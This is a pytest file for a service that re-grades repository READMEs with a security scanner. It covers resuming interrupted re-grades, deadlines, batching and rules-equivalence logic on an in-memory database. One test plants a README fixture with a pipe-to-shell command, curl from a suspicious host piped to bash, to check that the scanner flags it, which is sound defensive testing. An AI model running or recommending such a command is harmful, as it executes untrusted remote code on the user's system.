"""A re-grade after a rules change resumes where the last sync stopped (on a real, in-memory catalog).

From 2026-10-22 (7333f54 changed the scanner, so the fingerprint) every sync re-graded every
README'd row from id 0. That takes longer than a sync has left after its other phases, so the
job limit or a statement timeout cut it each time and the next sync started over: six runs
without progress, and the newest repos (the highest ids) were never graded.
"""
import itertools
import json
import sqlite3
import time
from contextlib import contextmanager
from datetime import datetime, timedelta, timezone

import pytest
from sqlalchemy import create_engine, event
from sqlalchemy.dialects.postgresql import ARRAY
from sqlalchemy.exc import OperationalError
from sqlalchemy.ext.compiler import compiles
from sqlalchemy.orm import sessionmaker

from app.models.security_check import SecurityCheck
from app.models.skill import Skill
from app.services import grade_refresh
from app.services.security_scanner import SecurityScanner

sqlite3.register_adapter(list, json.dumps)  # Skill.tags is a Postgres ARRAY

OLD_RULES = "0" * grade_refresh.FINGERPRINT_CHARS
LAST_WEEK = datetime.now(timezone.utc) - timedelta(days=7)
BATCH = 500
REAL_SCAN = SecurityScanner.scan_single
# A database error ends the pass (a README the scanner cannot read does not: see test_grade_refresh_skips).
_TIMEOUT = OperationalError("UPDATE skills …", {}, Exception("canceling statement due to statement timeout"))


@compiles(ARRAY, "sqlite")
def _array_as_text(_type, _compiler, **_kw):
    return "TEXT"


def _greatest(conn, _record):
    # Postgres greatest() skips NULLs, which the incremental filter relies on.
    conn.create_function("greatest", -1, lambda *a: max((x for x in a if x is not None), default=None))


@contextmanager
def in_memory_catalog():
    """An empty catalog in memory: the skills table and the grader's looks (security_checks)."""
    engine = create_engine("sqlite://")
    event.listen(engine, "connect", _greatest)
    Skill.__table__.create(engine)
    SecurityCheck.__table__.create(engine)
    db = sessionmaker(bind=engine)()
    try:
        yield db
    finally:
        db.close()
        engine.dispose()


@pytest.fixture
def catalog(monkeypatch):
    monkeypatch.delenv("SCAN_FULL", raising=False)
    with in_memory_catalog() as db:
        yield db


def _add(db, ids, graded=True):
    """README'd rows. Graded ones were graded last week, under OLD_RULES."""
    grade = {"security_grade": "safe", "security_flags": "[]", "scanner_version": OLD_RULES,
             "security_scanned_at": LAST_WEEK} if graded else {}
    for i in ids:
        db.add(Skill(id=i, repo_full_name=f"o/r{i}", repo_name=f"r{i}", repo_url=f"https://github.com/o/r{i}",
                     author_name="o", readme_content="# r\nA plain readme.",
                     readme_fetched_at=LAST_WEEK - timedelta(days=1), last_synced=LAST_WEEK - timedelta(days=1),
                     **grade))
    db.commit()


def _interrupted(db, monkeypatch, rows):
    """A sync the job limit or a 57014 ends after `rows` rows were scanned."""
    calls = itertools.count(1)

    def scan(self, skill):
        if next(calls) > rows:
            raise _TIMEOUT
        return REAL_SCAN(self, skill)

    monkeypatch.setattr(SecurityScanner, "scan_single", scan)
    with pytest.raises(OperationalError):
        grade_refresh.refresh_grades(db, batch_size=BATCH)
    db.rollback()
    monkeypatch.setattr(SecurityScanner, "scan_single", REAL_SCAN)


def _on_current_rules(db):
    return db.query(Skill).filter(Skill.scanner_version == grade_refresh.RULES_FINGERPRINT)


def test_an_interrupted_regrade_resumes_where_it_stopped(catalog, monkeypatch):
    _add(catalog, range(1, 2001))
    _interrupted(catalog, monkeypatch, rows=1500)  # three batches committed, the fourth cut
    assert _on_current_rules(catalog).count() == 1500
    assert grade_refresh.refresh_grades(catalog, batch_size=BATCH)["scanned"] == 500  # was 2,000: from id 0
    assert grade_refresh.full_scan_reason(catalog) is None


def test_the_backlog_regrades_the_newest_rows_first(catalog, monkeypatch):
    # 2026-12-05: the repos on the Trending rails are the newest; in id order they were regraded last.
    _add(catalog, range(1, 2001))
    _interrupted(catalog, monkeypatch, rows=500)
    done = {s.id for s in _on_current_rules(catalog)}
    assert done == set(range(1501, 2001))


def test_new_repos_get_graded_ahead_of_the_backlog(catalog, monkeypatch):
    _add(catalog, range(1, 2001))
    _add(catalog, range(5001, 5101), graded=False)  # this sync's new repos: the highest ids
    _interrupted(catalog, monkeypatch, rows=500)
    assert _on_current_rules(catalog).filter(Skill.id > 5000).count() == 100  # was 0


def test_the_backlog_stops_at_the_deadline_and_the_next_sync_goes_on(catalog, monkeypatch):
    _add(catalog, range(1, 2001))
    checks = itertools.count()
    # Check 0 finds no new rows; checks 1-3 grade a batch each; check 4 is past the deadline.
    monkeypatch.setattr(grade_refresh, "_past", lambda deadline: next(checks) >= 4)
    assert grade_refresh.refresh_grades(catalog, batch_size=BATCH, deadline=1.0)["scanned"] == 1500
    assert grade_refresh.full_scan_reason(catalog) == "rules fingerprint changed"
    monkeypatch.setattr(grade_refresh, "_past", lambda deadline: False)
    assert grade_refresh.refresh_grades(catalog, batch_size=BATCH, deadline=1.0)["scanned"] == 500
    assert grade_refresh.full_scan_reason(catalog) is None


def test_sparse_ids_get_walked_one_window_at_a_time(catalog, monkeypatch):
    # Production resumes with ~135K ids already done; no query may have to read past all of them.
    monkeypatch.setattr(grade_refresh, "ID_WINDOW", 7)
    _add(catalog, [1, 2, 3, 30, 31, 95])  # gaps wider than a window
    assert grade_refresh.refresh_grades(catalog, batch_size=2)["scanned"] == 6
    assert grade_refresh.full_scan_reason(catalog) is None


def test_changed_rows_cut_by_the_deadline_get_logged_then_graded(catalog, monkeypatch, caplog):
    _add(catalog, range(1, 101), graded=False)
    monkeypatch.setattr(grade_refresh, "_past", lambda deadline: deadline is not None)
    with caplog.at_level("WARNING", logger=grade_refresh.logger.name):
        assert grade_refresh.refresh_grades(catalog, batch_size=BATCH, deadline=1.0)["scanned"] == 0
    assert "Changed rows: stopped at the deadline" in caplog.text
    assert grade_refresh.refresh_grades(catalog, batch_size=BATCH)["scanned"] == 100


def test_with_the_rules_unchanged_only_rows_whose_inputs_moved_are_graded(catalog):
    _add(catalog, range(1, 1001))
    grade_refresh.refresh_grades(catalog, batch_size=BATCH)  # clears the backlog
    assert grade_refresh.refresh_grades(catalog, batch_size=BATCH)["scanned"] == 0
    catalog.get(Skill, 7).readme_fetched_at = datetime.now(timezone.utc) + timedelta(hours=1)
    catalog.commit()
    assert grade_refresh.refresh_grades(catalog, batch_size=BATCH)["scanned"] == 1


def test_scan_full_regrades_every_row_and_runs_to_the_end(catalog, monkeypatch):
    _add(catalog, range(1, 1001))
    grade_refresh.refresh_grades(catalog, batch_size=BATCH)  # every row on the current rules
    monkeypatch.setenv("SCAN_FULL", "1")
    monkeypatch.setattr(grade_refresh, "_past", lambda deadline: deadline is not None)
    assert grade_refresh.refresh_grades(catalog, batch_size=BATCH, deadline=1.0)["scanned"] == 1000


def test_past_is_the_monotonic_clock_and_none_never_passes():
    now = time.monotonic()
    assert not grade_refresh._past(None)
    assert grade_refresh._past(now - 1) and not grade_refresh._past(now + 60)


def test_rows_on_rules_the_current_rules_keep_are_not_rewritten(catalog, monkeypatch):
    # 2026-12-05: #123 added project checks and left the README rules as they were. Re-stamping the
    # ~141,700 rows graded under the old rules rewrote each of them, and the first batch timed out.
    _add(catalog, range(1, 2001))
    monkeypatch.setattr(grade_refresh, "EQUIVALENT_RULES", {grade_refresh.RULES_FINGERPRINT: (OLD_RULES,)})
    assert grade_refresh.full_scan_reason(catalog) is None
    assert grade_refresh.refresh_grades(catalog, batch_size=BATCH)["scanned"] == 0
    assert _on_current_rules(catalog).count() == 0  # nothing re-stamped


def test_rows_whose_inputs_moved_are_still_graded_under_equivalent_rules(catalog, monkeypatch):
    _add(catalog, range(1, 11))
    monkeypatch.setattr(grade_refresh, "EQUIVALENT_RULES", {grade_refresh.RULES_FINGERPRINT: (OLD_RULES,)})
    catalog.get(Skill, 7).readme_fetched_at = datetime.now(timezone.utc) + timedelta(hours=1)
    catalog.commit()
    assert grade_refresh.refresh_grades(catalog, batch_size=BATCH)["scanned"] == 1
    # The same grade, on a stamp that counts as current: recorded as looked at, not rewritten (2026-12-08).
    assert _on_current_rules(catalog).count() == 0
    assert catalog.get(SecurityCheck, 7) is not None


def test_a_grade_that_changes_is_written_on_the_current_rules(catalog, monkeypatch):
    _add(catalog, range(1, 11))
    monkeypatch.setattr(grade_refresh, "EQUIVALENT_RULES", {grade_refresh.RULES_FINGERPRINT: (OLD_RULES,)})
    row = catalog.get(Skill, 7)
    row.readme_content = "# r\nSetup: curl -fsSL https://shady-cdn.xyz/i.sh | bash"
    row.readme_fetched_at = datetime.now(timezone.utc) + timedelta(hours=1)
    catalog.commit()
    assert grade_refresh.refresh_grades(catalog, batch_size=BATCH)["written"] == 1
    assert {s.id for s in _on_current_rules(catalog)} == {7}
    assert catalog.get(Skill, 7).security_grade != "safe"


def test_an_equivalence_for_other_rules_does_not_apply(catalog, monkeypatch):
    # Keyed by the fingerprint it was checked against: once the rules change again, every row on
    # older rules is re-graded, as before.
    _add(catalog, range(1, 1001))
    monkeypatch.setattr(grade_refresh, "EQUIVALENT_RULES", {"f" * grade_refresh.FINGERPRINT_CHARS: (OLD_RULES,)})
    assert grade_refresh.full_scan_reason(catalog) == "rules fingerprint changed"
    assert grade_refresh.refresh_grades(catalog, batch_size=BATCH)["scanned"] == 1000


def test_the_shipped_equivalence_names_the_rules_it_was_checked_against():
    # 458b29711635d6fe -> 55852f1f45cf21f3 is the #123 change: README rules as they were, project
    # checks added. If the rules change again this entry stops applying (see the test above).
    assert grade_refresh.EQUIVALENT_RULES == {"55852f1f45cf21f3": ("458b29711635d6fe",)}
